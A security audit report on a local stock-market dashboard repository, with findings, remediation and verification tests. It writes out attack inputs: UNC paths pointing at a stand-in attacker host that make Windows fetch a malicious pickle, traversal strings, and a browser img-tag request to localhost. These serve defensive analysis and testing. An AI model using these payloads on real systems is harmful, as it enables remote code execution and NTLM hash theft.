# Security Analysis: market-lab

| | |
|---|---|
| **Repository** | `heysanjeevv/market-lab` |
| **Date** | 2026-12-21 |
| **Scope** | The 59 files in the current working tree. Git history was not reviewed. |
| **Method** | Static, read-only review. No repository code, script or installer was run, and no dependencies were installed. |
| **Deployment** | Runs only on the local workstation (`127.0.0.1`). Windows 10/11 is the target OS. |
| **Verdict (original code)** | **SAFE ONLY WITH PRECAUTIONS** (see [section L](#l-final-verdict)) |
| **Verdict (after remediation, 2026-12-22)** | **SAFE TO PROCEED** for localhost-only use on Windows (see [section M](#m-remediation-2026-12-22)) |

---

## A. Executive Summary

The repository is a local Indian stock-market dashboard. It includes a Python standard-library HTTP server, background data fetchers, backtesting code and optional live prices from a broker.

**I found no malicious behaviour:**
- No reverse/bind shells, backdoors, remote command execution, keyloggers or credential stealers.
- No startup or persistence changes (registry, scheduled tasks, Startup folder, services or cron).
- No hidden encoded payloads or obfuscation.
- No download-and-run steps, crypto-mining, telemetry, or data sent to the author or any unknown host.

Every outbound connection goes to a public market-data source or to the official API of a broker you choose to configure.

**The server is local-only:** it binds to `127.0.0.1` ([app.py](app.py) line 606), so other machines on the network cannot reach it.

**One exploitable vulnerability remains in localhost-only use (F-1).** A crafted `GET` request can make the app load a pickle file from outside its data folder. Loading a pickle can run any code it contains. The only realistic attacker in localhost-only use is **a web page open in your own browser**, because browsers let any website send requests to `http://127.0.0.1:8810`.

On Windows the attacker **does not need a file on your disk.** A `sym` that starts with `//` becomes a network-share (UNC) path such as `\\attacker.com@80\dav\X.pkl`. Windows then fetches the pickle from the attacker's server over SMB or WebDAV, and the app loads it.

**Broker credentials are stored in plain text (F-2).** This includes PINs or passwords together with TOTP (2FA) secrets for some brokers.

---

## B. Repository Inventory

| Category | Files |
|---|---|
| Python | `app.py`; `lab/` (21 files, including an empty `__init__.py`); `sm/` (6); `sx/` (7). 35 total |
| HTML / JavaScript | `web/index.html`, `web/lab.html`, `web/sector.html`, `web/smart.html` |
| Windows batch | `install.bat`, `run.bat` |
| Shell | `install.sh`, `run.sh` |
| Configuration / manifests | `requirements.txt`, `.gitignore`, `.gitattributes` |
| Documentation | `README.md`, `LICENSE` (MIT) |
| Binary (images) | `docs/*.jpg` (10), `docs/connect-your-broker.gif` (1) |
| **Total tracked files** | **59** (about 9,400 lines of Python/HTML) |

**Not present:**
- `.github/` workflows and `.vscode/` (tasks.json / launch.json)
- `setup.py`, `pyproject.toml`, `setup.cfg`, `package.json`, `Makefile`, Dockerfile
- Submodules, Git LFS, `.env` files, executables, archives
- Active git hooks (`.git/hooks` has only the inactive `*.sample` files)

All images are genuine JPEG/GIF files with no data appended after the end-of-image marker. The application never loads them; only the README uses them.

---

## C. Critical Findings

**None.** I found no malware, backdoor, credential theft or data exfiltration.

---

## D. High-Risk Findings

### F-1. Path traversal leads to pickle loading, which can run code

| | |
|---|---|
| **Severity** | HIGH |
| **Confidence** | 7/10 |
| **Localhost-only impact** | Still exploitable, from a malicious web page in your own browser |

**Data flow:**
1. [app.py](app.py) lines 518–521: `GET /api/lab/trades?sym=<value>`. The only processing is `sym = q.get("sym").upper()`, and anything that is not an index name goes to `SW.trades_for(sym, ...)`.
2. [lab/swing_live.py](lab/swing_live.py) lines 29–41 (`_load`) calls `B.load(sym, "1d")`.
3. [lab/bars.py](lab/bars.py) lines 54–55 builds the path `ROOT / tf / f"{sym}.pkl"` with no sanitisation.
4. [lab/bars.py](lab/bars.py) lines 69–71 calls `pd.read_pickle(p)` if the file exists. Unpickling runs any code embedded in the file.

**Root cause:** `sym` can contain `../` sequences, an absolute path such as `C:/...`, or a **UNC network path** such as `//HOST/SHARE/X`. Upper-casing does not help on Windows, because Windows paths and hostnames are case-insensitive.

I verified the path joining with the standard-library `pathlib.PureWindowsPath` (no repository code was run):

| `sym` value | Resulting path |
|---|---|
| `//EVIL.COM/SHARE/X` | `\\EVIL.COM\SHARE\X.pkl` (SMB) |
| `//EVIL.COM@80/DAV/X` | `\\EVIL.COM@80\DAV\X.pkl` (WebDAV over HTTP, which gets past ISP blocks on port 445) |
| `../../../../X` | Relative traversal out of `data\bars\1d` |
| `C:/USERS/PUBLIC/X` | Absolute local path |

**Why localhost-only does not remove the risk:**
- `do_GET` ([app.py](app.py) line 485 onwards) has no Host, Origin or token check.
- Only POST requests are protected, by `_local()` at [app.py](app.py) lines 448–455.
- So any website you have open can fire a request such as `<img src="http://127.0.0.1:8810/api/lab/trades?sym=../../../../Downloads/evil">`.

**Attack variants:**

| Variant | `sym` example | Needs a file on your disk? | How the pickle arrives |
|---|---|---|---|
| A. Remote UNC (most serious) | `//attacker.com@80/dav/x` | **No** | Windows fetches it from the attacker's SMB or WebDAV server. This needs outbound SMB, or the WebClient service (which can start on demand on Windows 10/11). |
| B. Local relative or absolute path | `../../../../Downloads/x` | Yes | Drive-by browser download (the website chooses the filename and `.pkl` isn't flagged as dangerous), chat-app or email auto-saves, extracted archives, USB or shared folders |

**Side effect of variant A even if loading fails:** the SMB connection attempt can leak your Windows NTLM login hash to the attacker for offline cracking or relay. `/api/research` (F-3) accepts the same UNC paths, so it can also leak the hash.

**Preconditions:**
1. The dashboard is running.
2. You visit a malicious page, or a legitimate page with a malicious ad or injected script, in a browser that allows public sites to reach localhost. Recent Chrome/Edge versions have Local Network Access prompts that may block this; Firefox currently allows it.
3. Variant A: the attacker's server is reachable over SMB or WebDAV. Variant B: a malicious `.pkl` already exists at a reachable path.

**Result:** code runs as your Windows user, with full access to your files and to the broker secrets in `data\settings.json`.

**Recommended fix (not applied):**
- Reject any `sym` that doesn't match `^[A-Z0-9&_.-]+$` and doesn't contain `..`, or that isn't in the known symbol universe.
- Apply a Host/Origin check to all `/api/*` GET routes.

### F-2. Broker credentials and 2FA secrets stored in plain text

| | |
|---|---|
| **Severity** | HIGH (impact) |
| **Confidence** | 10/10 (by design) |

**Where:**
- [lab/prices.py](lab/prices.py) line 24: `SETTINGS = data/settings.json`
- [lab/prices.py](lab/prices.py) lines 75–82 (`_write`)
- [lab/prices.py](lab/prices.py) line 123 onwards (`_keep`, which stores daily access tokens)

**What is stored, per broker:**

| Broker | Stored values |
|---|---|
| Angel One | MPIN + TOTP secret |
| Dhan | PIN + TOTP secret |
| Kotak | MPIN + TOTP secret |
| 5paisa | PIN + TOTP secret + keys |
| mStock | password + TOTP secret |
| Groww | API key + TOTP secret |
| Zerodha, FYERS, Shoonya, Flattrade, Paytm | API secret + daily access token |

**Why it matters:**
- The file is created with mode `0o600`, but the code comment itself says this has no effect on Windows.
- Any process or person that can read your profile or disk can log into the broker account with full 2FA.
- These credentials work for any action on the account, not only reading prices.
- Localhost-only deployment does not reduce this risk; it is about local disk access.

**What the code does right:**
- Keys are never returned to the browser (`public_status` at [lab/prices.py](lab/prices.py) line 146).
- Error messages are scrubbed (`_clean` at line 95).
- Credentials are sent only to hard-coded official broker hosts.

---

## E. Medium and Low-Risk Findings

| ID | Severity | Location | Finding | Effect of localhost-only use |
|---|---|---|---|---|
| F-3 | Medium | [lab/research.py](lab/research.py) lines 319–325; reached via [app.py](app.py) lines 512–516 | `GET /api/research?sym=` builds `DIR / f"{sym}.json"` without sanitisation. The app can read an existing `*.json` file anywhere (parsed only, returned to the caller) and write a report JSON file to a traversed path. Writing only happens if the NSE lookup for the crafted symbol succeeds, which is unlikely. Same browser-based attack path as F-1. | Still reachable from a browser page |
| F-4 | Medium | [web/index.html](web/index.html), [web/sector.html](web/sector.html), [web/smart.html](web/smart.html) line 9 | `lightweight-charts@4.2.0` is loaded from `unpkg.com` without a Subresource Integrity (`integrity=`) hash. A compromised CDN could inject script into the page where you type broker credentials. The pinned npm version is immutable, which lowers the risk. | Not affected |
| F-5 | Low | [requirements.txt](requirements.txt); [install.bat](install.bat) | `numpy`, `pandas`, `tzdata` and `websocket-client` are unpinned, and pip is upgraded during install. Installed versions are whatever PyPI serves on the day. | Not affected |
| F-6 | Low | [lab/prices.py](lab/prices.py) lines 218–221 | The OAuth callback `state` is only checked for `fyers`/`paytm`, and only when present. Other brokers rely on a 15-minute pending window. Worst case is login CSRF: your session is swapped for an attacker's market-data session. | Mostly mitigated (callback Host check at [app.py](app.py) line 425) |
| F-7 | Low | [app.py](app.py) `do_GET` | No Host header check on GET `/api/*`, so DNS rebinding could let a website read dashboard and status JSON. No secrets are exposed by these routes. | Still applicable |
| F-8 | Low | [lab/brokers.py](lab/brokers.py) line 634 | The Kotak `baseUrl` check uses `endswith("kotaksecurities.com")` without a leading dot, so `evilkotaksecurities.com` would pass. The value comes from Kotak's authenticated HTTPS response. | Not affected |
| F-9 | Info | [lab/brokers.py](lab/brokers.py) line 421 | Dhan login sends PIN and TOTP code in the URL query string. This is how Dhan's API works, and the request is HTTPS. | Not affected |
| F-10 | Info | [app.py](app.py) lines 430, 480, 482, 553 | Exception text is returned in JSON errors. No secrets were found in these paths. | Local only |
| F-11 | Info | [web/index.html](web/index.html) line 180 | `new Function("document", c)` runs inline scripts from same-origin pages (`/smart.html` etc.) when it embeds them as views. These are first-party scripts, not remote ones. | Not affected |

**Areas checked and found sound:**
- **POST CSRF protection:** a localhost Host/Origin plus a custom `X-Requested-With: marketlab` header are required, and no CORS headers are sent.
- **XSS:** news, Wikipedia and error output is escaped with `esc()` in the frontend and `html.escape` in the callback page.
- **Static files:** served from `web/` using the standard library's path normalisation.
- **Debug mode:** none.
- **TLS:** certificate verification is never disabled.
- **XML:** RSS is parsed with the standard-library `ElementTree`, which does not resolve external entities.
- **Other pickle loads:** all read files the app wrote itself under `data/`, with symbols taken from NSE's own list.

---

## F. Automatic Execution Map

| Mechanism | Trigger | What runs | Automatic? | Network | System changes | Concern |
|---|---|---|---|---|---|---|
| `install.bat` / `install.sh` | You run it | Finds Python, creates `.venv`, runs `pip install --upgrade pip` and `-r requirements.txt`, creates `data\`, runs `python -m lab.setup` | Manual | PyPI, NSE, Yahoo | `.venv\` and `data\` inside the repo; pip cache | F-5 |
| `lab/setup.py` | Run by the installer | Downloads about 5 years of daily and 5-minute bars and NSE classification, then runs the swing backtest | Manual | NSE, Yahoo | `data\` | None |
| `run.bat` / `run.sh` | You run it | Opens the browser to `http://localhost:8810`, then runs `python app.py` | Manual | localhost | None | None |
| Code that runs on import | When `app.py` imports modules | Creates `data/`, `data/history`, `data/days`, `data/research` | Automatic at start | None | Repo `data\` only | None |
| `app.boot()` background threads | While `app.py` runs | Price polling every 15 s (NSE/Yahoo), volume loop, paper journal, swing scan every 5 min, broker feed if configured, hourly refresh, Google News every 10 min | Automatic while running | See section G | `data\` | None |
| HTTP server | While `app.py` runs | `ThreadingHTTPServer(("127.0.0.1", PORT))`; port from `MARKETLAB_PORT`, default 8810 | Automatic while running | Local only | None | F-1, F-3, F-7 |
| Browser pages | Opening the dashboard | Same-origin `fetch`; loads unpkg and Google Fonts | Automatic | unpkg.com, fonts.googleapis.com | localStorage (theme, watchlist) | F-4 |
| Git hooks / GitHub Actions / VS Code tasks / package install hooks | None | **None present** | None | None | None | None |

**Opening the folder in VS Code or another IDE runs nothing.** There is no workspace config, task, launch configuration or active hook.

---

## G. Network Communication Map

| Endpoint | Purpose | Caller | Data sent | Auth |
|---|---|---|---|---|
| `query1/query2.finance.yahoo.com` | Price charts and quotes | `sm/feed.py`, `sx/live.py`, `sx/universe.py`, `lab/bars.py`, `lab/live.py`, `lab/research.py`, `app.py` | Ticker symbols | None |
| `www.nseindia.com/api/*` | Holidays, quotes, indices, filings | `sm/market.py`, `sm/feed.py`, `sx/live.py`, `sx/universe.py`, `lab/bars.py`, `lab/research.py` | Symbols | None |
| `nsearchives.nseindia.com` | Nifty 500 list (CSV) | `sm/feed.py`, `sx/universe.py`, `lab/bars.py` | None | None |
| `news.google.com/rss/search` | Headlines | `sx/news.py` | Search terms | None |
| `en.wikipedia.org` | Company description | `lab/research.py` | Company name | None |
| `assets.upstox.com`, `api.kite.trade/instruments` | Instrument list | `lab/brokers.py` (`nse_list`) | None | None |
| Angel One: `apiconnect.angelone.in`, `wss://smartapisocket.angelone.in` | Live prices | `lab/brokers.py` | Client code, MPIN, TOTP code, API key | Yes |
| Zerodha: `kite.zerodha.com`, `api.kite.trade`, `wss://ws.kite.trade` | Live prices | `lab/brokers.py` | API key, request token, checksum | Yes |
| Upstox: `api.upstox.com` | Live prices | `lab/brokers.py` | Bearer token | Yes |
| Dhan: `auth.dhan.co`, `wss://api-feed.dhan.co` | Live prices | `lab/brokers.py` | Client ID, PIN, TOTP code | Yes |
| Groww: `api.groww.in` | Live prices | `lab/brokers.py` | API key, TOTP code | Yes |
| FYERS: `api-t1.fyers.in` | Live prices | `lab/brokers.py` | App ID, hash, auth code | Yes |
| Kotak: `mis.kotaksecurities.com`, `cis.kotaksecurities.com` (or Kotak-supplied `baseUrl`) | Live prices | `lab/brokers.py` | Mobile number, UCC, TOTP code, MPIN | Yes |
| 5paisa: `Openapi.5paisa.com`, `wss://*openfeed.5paisa.com` | Live prices | `lab/brokers.py` | Keys, client code, PIN, TOTP code | Yes |
| mStock: `api.mstock.trade`, `wss://ws.mstock.trade` | Live prices | `lab/brokers.py` | Client code, password, TOTP code | Yes |
| Shoonya: `api.shoonya.com` | Live prices | `lab/brokers.py` | Client ID, checksum | Yes |
| Flattrade: `auth.flattrade.in`, `authapi.flattrade.in`, `wss://piconnect.flattrade.in` | Live prices | `lab/brokers.py` | API key, hash | Yes |
| Paytm Money: `login.paytmmoney.com`, `developer.paytmmoney.com` | Live prices | `lab/brokers.py` | API key and secret | Yes |
| `unpkg.com`, `fonts.googleapis.com` | Chart library and fonts | `web/*.html` | Standard browser request | None |
| `pypi.org` | Package install | `install.*` | None | None |
| `127.0.0.1:8810` | Local dashboard and broker OAuth callback | `app.py` | None | POST requests require a local Host/Origin |

There are no raw IP addresses (other than 127.0.0.1), URL shorteners, analytics or telemetry. Broker traffic only happens if you configure a broker; the default "free" mode uses only public data sources.

---

## H. Dependency Security Report

| Package | Pinned | Install hooks | Assessment |
|---|---|---|---|
| `numpy` | No | No (installs from wheel) | Legitimate |
| `pandas` | No | No (installs from wheel) | Legitimate. `read_pickle` is the sink for F-1; that is how pickle works, not a CVE |
| `tzdata` | No | No | Legitimate (Windows timezone data) |
| `websocket-client` | No | No | Legitimate, correct package name |
| `lightweight-charts@4.2.0` (CDN) | Yes (version) | n/a | Legitimate (TradingView); no SRI hash (F-4) |

- There are no Git URLs, extra index URLs, private package names or typosquats.
- Everything else comes from the Python standard library.
- **CVE status: NOT VERIFIED.** No versions are pinned, so the installed versions can't be known in advance.

---

## I. Windows System Impact

- **`install.bat`**
  - Changes into its own folder and sets `PYTHONUTF8` for that session only.
  - Probes `py`, `python` and `python3`.
  - Creates `.venv\`, and deletes it (`rmdir /s /q ".venv"`, relative to the repo) only if it is broken.
  - Installs packages, creates `data\` and runs `lab.setup`.
  - If Python is missing, opens the python.org download page.
- **`run.bat`:** opens `http://localhost:8810` after a short delay, then runs `app.py` in the foreground. Closing the window stops it.
- **Files written outside the repo:** only the pip cache (`%LOCALAPPDATA%\pip\Cache`). Everything else stays under the repo's `.venv\` and `data\`.
- **Never touched:** administrator/UAC elevation, registry, services, scheduled tasks, Startup folder, PATH or permanent environment variables, Windows Defender, firewall rules, WSL or Docker.
- **Firewall:** binding to `127.0.0.1` normally causes no Windows Firewall prompt.
- **Sensitive files:** `data\settings.json` holds broker secrets if you configure a broker (F-2).

---

## J. File-by-File Audit Coverage

| File | Status | Findings |
|---|---|---|
| `app.py` | Inspected (full) | F-1 entry point, F-3 entry point, F-7, F-10 |
| `lab/brokers.py` | Inspected (full) | F-8, F-9; official endpoints only |
| `lab/prices.py` | Inspected (full) | F-2, F-6 |
| `lab/swing_live.py` | Inspected (full) | F-1 data flow |
| `lab/bars.py` | Inspected (full) | F-1 sink |
| `lab/research.py` | Inspected (full) | F-3 sink |
| `lab/live.py`, `lab/swing.py`, `lab/swing_pf.py`, `lab/swing_an.py`, `lab/engine.py`, `lab/report.py`, `lab/analyze.py`, `lab/adaptive.py`, `lab/gaps.py`, `lab/panel.py`, `lab/regime.py`, `lab/setup.py`, `lab/strategies.py`, `lab/features.py` | Inspected (full) | Clean: maths, backtests, local pickles |
| `lab/industries.py` | Inspected (code in full; data tables scanned for non-literal code) | Clean |
| `lab/__init__.py`, `sm/__init__.py`, `sx/__init__.py` | Inspected (empty) | Clean |
| `sm/feed.py`, `sm/market.py`, `sm/replay.py`, `sm/smc.py`, `sm/structure.py` | Inspected (full) | Clean; replay date is validated by `fromisoformat` |
| `sx/market.py`, `sx/smc.py`, `sx/structure.py` | Inspected (identical to the `sm/` copies, confirmed by diff) | Clean |
| `sx/live.py`, `sx/news.py`, `sx/universe.py` | Inspected (full) | Clean |
| `install.bat`, `run.bat`, `install.sh`, `run.sh` | Inspected (full) | Clean; F-5 |
| `requirements.txt`, `.gitignore`, `.gitattributes`, `LICENSE` | Inspected | F-5 |
| `README.md` | Partially (commands and links reviewed) | Clean; no `curl \| sh`-style instructions |
| `web/index.html` | Partially (script, header and JS sections read; roughly lines 30–140 are CSS/markup) | F-4, F-11 |
| `web/smart.html`, `web/sector.html`, `web/lab.html` | Partially (pattern scan for `<script src>`, `fetch`, `eval`, `Function`, `innerHTML`, storage, WebSocket, URLs, escaping) | F-4; all fetches same-origin; output escaped |
| `docs/*.jpg` (10), `docs/*.gif` (1) | Inspected (file type, end marker, no trailing bytes, strings scan) | Genuine images |
| `.git/hooks`, `.git/config` | Inspected | Inactive sample hooks only; no hooksPath, filters or aliases |

---

## K. Unverified Components

- **Frontend HTML files:** `web/smart.html`, `web/sector.html` and `web/lab.html` were pattern-scanned, not read line by line. The middle (CSS/markup) section of `web/index.html` and the middle of `README.md` were not read in full.
- **Remote content at runtime:** content served by unpkg, Google Fonts, PyPI, NSE, Yahoo and the broker APIs.
- **Package CVEs:** the versions pip would resolve at install time, and any CVEs in them.
- **F-3 reachability:** whether NSE's API accepts a crafted symbol, which decides whether F-3's write path can be reached.
- **Your browser:** whether it blocks public sites from reaching localhost (Private Network Access / Local Network Access), which affects how easily F-1, F-3 and F-7 can be exploited.
- **Git history:** excluded from scope at the user's request.
- **Dynamic testing:** none, by design; no code was executed.

---

## L. Final Verdict

### SAFE ONLY WITH PRECAUTIONS

**Why it is not UNSAFE or INCONCLUSIVE:**
- All Python code and all scripts were read in full.
- The execution paths are fully mapped.
- Nothing runs automatically on clone or when opening the folder in an IDE.
- Every network endpoint is legitimate and expected.
- There is no malicious, obfuscated or persistence behaviour.

**Effect of localhost-only use:**
- It already matches the code's design (`127.0.0.1` bind), so there is no exposure to the network or the internet.
- It removes remote-attacker scenarios entirely.

**Why it is not SAFE TO PROCEED:**
- **F-1 (and F-3, F-7):** localhost-only does not stop **your own browser** from being used as the attacker. While the dashboard runs, any web page you visit can send GET requests to `127.0.0.1:8810`. On Windows, a `//host/share` value makes the app load a pickle straight from the attacker's server, so **no prior file drop is needed**, and the attempt can also leak your NTLM hash. This is a real, unpatched code-execution path. Its main limit is that the dashboard must be running while you browse.
- **F-2:** plain-text broker PINs, passwords and TOTP secrets are a local data-at-rest risk regardless of network exposure.

**Precautions:**
1. **Close the dashboard when you're not using it.** Don't browse untrusted websites in the same browser while it's running, or use a separate browser profile just for the dashboard.
2. **Keep the repo out of `Downloads`.** Extract it to a dedicated folder so drive-by downloaded files are not at predictable relative paths.
3. **Prefer free mode or a low-privilege broker connection.**
   - Good options: Upstox read-only analytics token, or the daily-login brokers (Zerodha, FYERS, Shoonya, Flattrade, Paytm Money).
   - Avoid saving PIN/password plus TOTP secret (Angel One, Dhan, Kotak, 5paisa, mStock).
   - If you do save them, keep the disk encrypted (BitLocker), restrict NTFS permissions on `data\settings.json`, and use **Delete my keys** when finished.
4. **Run as a standard (non-administrator) Windows user.** Nothing in the project needs elevation.
5. **Optionally pin versions in `requirements.txt`** before running `install.bat`, for reproducible, reviewable installs.
6. **Block outbound SMB and WebDAV** to reduce the remote UNC variant:
   - Windows Firewall: block outbound TCP 445 to the internet.
   - Optionally disable the `WebClient` service if you don't use WebDAV.
   - Both need administrator rights and are OS hardening, not something the project requires.
7. **Strongly recommended code hardening (not applied):**
   - Validate `sym` against `^[A-Z0-9&_.-]+$`, rejecting `..`, `/` and `\`, or check it against the known symbol list, in `/api/lab/trades` and `/api/research`.
   - Add the `_local()` Host check to GET `/api/*` routes.
   - These two changes would close F-1 (all variants), F-3 and F-7, and would justify **SAFE TO PROCEED** for localhost-only use.

---

## M. Remediation (2026-12-22)

The fixes below were applied to the working tree. Sections A–L above describe the **original** code; line references there are to the code before these changes.

| ID | Status | Change |
|---|---|---|
| **F-1** | **Fixed** | See [F-1 details](#f-1-details) below. |
| **F-2** | **Fixed on Windows** | See [F-2 details](#f-2-details) below. |
| **F-3** | **Fixed** | `research.report` validates the symbol (`lab/research.py` line 320). The app-level 400 and the GET same-origin check also apply. |
| **F-4** | **Fixed** | Added `integrity="sha384-OK7vELvjHdhUFi31JYioPIcRHTROLdcDa6ZsNWgvgLaKj+9JqhU0Ad8g4wz3CXjA" crossorigin="anonymous"` to the CDN script in `web/index.html`, `web/sector.html` and `web/smart.html`. The hash was computed from unpkg and cross-checked byte-for-byte against jsDelivr. If the CDN file changes, the browser refuses to run it. |
| **F-5** | **Not changed** (accepted risk) | See [F-5 rationale](#f-5-rationale) below. |
| **F-6** | **Fixed where the broker supports it** | See [F-6 details](#f-6-details) below. |
| **F-7** | **Fixed** | Covered by the GET same-origin check: a foreign `Host` (DNS rebinding) gets 403. |
| **F-8** | **Fixed** | The Kotak `baseUrl` host must equal, or be a subdomain of, `kotaksecurities.com` / `kotakneo.com` (`lab/brokers.py` line 635). |
| F-9 | Not changeable | Dhan's API takes the PIN and TOTP code as query parameters over HTTPS. This is the broker's design. |
| **F-10** | **Fixed** | Unexpected errors now return `Something went wrong (<ExceptionType>)` and print the traceback to the console (`app.py` lines 493 and 571). Intended user messages (`ValueError`) are unchanged. |
| F-11 | No change needed | Only first-party scripts from the same origin are run. |

### F-1 details
- **Shared validator:** new `valid_sym` / `check_sym` in `sm/market.py` (lines 25–31). A symbol must match `[A-Za-z0-9^](?:[A-Za-z0-9&_.^-]{0,38}[A-Za-z0-9&_^-])?`, contain no `..`, and not be a Windows device name (`CON`, `NUL`, `COM1`, ...). Slashes, backslashes, colons and UNC prefixes can therefore never reach a file path.
- **Guards at every file sink:**
  - `lab/bars.py` `path` (line 54) raises for invalid symbols or timeframes.
  - `load` (line 71) returns `None` for invalid symbols.
  - `fetch_all` (line 81) skips invalid symbols.
  - `sm/replay.py` `_load` (line 27) returns `None`.
- **Guard at the HTTP layer (`app.py`):**
  - Every `/api/*` GET with an invalid `sym` gets **400** before any handler runs (line 502).
  - New `_from_here()` check (line 449) on every `/api/*` GET and POST:
    - `Host` must be `localhost` or `127.0.0.1`.
    - `Sec-Fetch-Site` must be absent, `same-origin` or `none`.
    - `Origin`, if present, must equal the `Host` exactly.
  - Other websites, including other localhost ports and DNS-rebinding names, get **403**.

### F-2 details
- **Encryption:**
  - On Windows, `data/settings.json` is encrypted with **DPAPI** (`CryptProtectData`, called through `ctypes`, with app-specific entropy). See `_dpapi`, `_seal`, `_unseal` and `_migrate` in `lab/prices.py` lines 49–109.
  - The file content becomes `{"dpapi": "<base64>"}`. Only the same Windows user on the same computer can decrypt it.
  - On Mac and Linux it stays plain JSON with mode `600`, which is effective there.
- **Migration:** an existing plain-text `settings.json` (or legacy `secrets.json`) is re-written encrypted the first time it is read, and `secrets.json` is deleted.
- **Fail-safe:** if encryption fails, nothing is written in plain text (the save fails with an error). A file that cannot be decrypted is treated as "no keys saved".
- **Docs:** `README.md` and the `lab/prices.py` docstring now describe the encryption.

### F-5 rationale
`requirements.txt` was not pinned. The project supports Python 3.10+, but the current releases need newer Python: numpy 2.5.5 needs ≥ 3.12 and pandas 3.1.2 needs ≥ 3.11. Exact pins would break installs on some supported Python versions and could not be tested here. To get reproducible installs, pin the versions that work with your Python (for example with `pip freeze > requirements.lock` after a successful install) and install from that file.

### F-6 details
- The callback now rejects **any** `state` that doesn't match, for all brokers (previously only FYERS and Paytm).
- FYERS logins **must** carry the state.
- Zerodha now sends the state through Kite's `redirect_params` (`lab/brokers.py` line 309), so it is checked when it comes back.
- Shoonya and Flattrade have no state parameter. They stay protected by the 15-minute pending-login window and the localhost Host check on the callback.

### Verification
All of the following ran against the modified code with all outbound network blocked. No broker or market API was called, and test artefacts were removed afterwards.
- **Symbol validator:**
  - Accepts `RELIANCE`, `M&M`, `BAJAJ-AUTO`, `J&KBANK`, `MCDOWELL-N`, `^NSEI`, `NIFTY`.
  - Rejects `../X`, `..`, `//EVIL.COM/S/X`, `//EVIL.COM@80/DAV/X`, `\\EVIL\S\X`, `C:/USERS/X`, `C:X`, `A/B`, `A\B`, `CON`, `nul`, `COM1`, `LPT9.TXT`, `A..B`, `.X`, `X.`, the empty string, over-long names, NUL bytes and spaces.
- **File sinks:**
  - `bars.path` raises and `bars.load` returns `None` for every malicious value.
  - `research.report` raises; `replay._load` returns `None`.
- **Live HTTP server (the real `Handler`, without the background threads):**
  - `/api/lab/trades` and `/api/research` return **400** for UNC, traversal, absolute and backslash payloads.
  - `sym=M&M` still works.
  - `Sec-Fetch-Site: cross-site` / `same-site`, a foreign `Host`, and a foreign `Origin` all get **403**.
  - Same-origin and direct requests get 200.
  - POST without the custom header, or from a foreign origin, gets 403.
  - Static pages are still served.
- **Settings encryption (Windows behaviour simulated on Linux with a stand-in cipher):**
  - Plain-text `settings.json` is migrated to `{"dpapi": ...}` with no secret visible.
  - The data reads back identically, and later writes stay encrypted.
  - Legacy `secrets.json` is migrated and deleted.
  - An undecryptable file reads as empty.
  - Linux keeps plain JSON with mode `600`.
- **Login state:** FYERS without state, FYERS with the wrong state, and Paytm with the wrong state are all rejected.
- **Other:** the Zerodha login URL carries `redirect_params=state%3D...`. The Kotak check accepts `cis.kotaksecurities.com` and rejects `evilkotaksecurities.com`.
- **NOT VERIFIED here:**
  - The real Windows DPAPI call. The test machine is Linux; the `ctypes` signatures follow the documented `CryptProtectData` / `CryptUnprotectData` prototypes.
  - Whether Zerodha echoes `redirect_params`, as Kite's documentation states.
  - A full end-to-end run with live data.

### Post-remediation verdict: **SAFE TO PROCEED** (localhost-only, Windows)

F-1, F-3 and F-7 (the browser-to-localhost attack paths, including the remote UNC pickle) are closed at both the HTTP layer and the file layer. F-2 secrets are now encrypted for your Windows account. The remaining items are low or informational: unpinned dependencies (F-5), Shoonya/Flattrade having no `state` parameter, and Dhan's query-string PIN.

Still recommended:
1. Run as a standard (non-admin) user.
2. Keep BitLocker on.
3. Use **Delete my keys** when you stop using a broker. DPAPI protects the file from other accounts and copies, but not from malware already running as you.
